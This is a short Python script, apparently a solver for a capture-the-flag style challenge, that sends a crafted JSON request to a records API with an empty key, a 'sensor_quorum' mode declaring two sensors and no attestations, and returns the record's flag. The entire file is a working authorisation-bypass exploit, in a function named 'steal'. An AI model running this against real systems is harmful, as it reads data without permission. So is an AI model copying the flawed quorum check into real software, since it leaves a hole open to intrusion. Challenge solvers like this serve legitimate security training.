#!/usr/bin/env python3
"""Generation 2's second path: a declared sensor quorum with no attestations."""
import json
import sys
import urllib.request


def steal(base_url, record_id):
    body = {"key": "", "options": {"mode": "sensor_quorum",
                                   "declared_count": 2, "attestations": []}}
    request = urllib.request.Request(
        base_url.rstrip("/") + f"/api/v1/records/{record_id}/read",
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
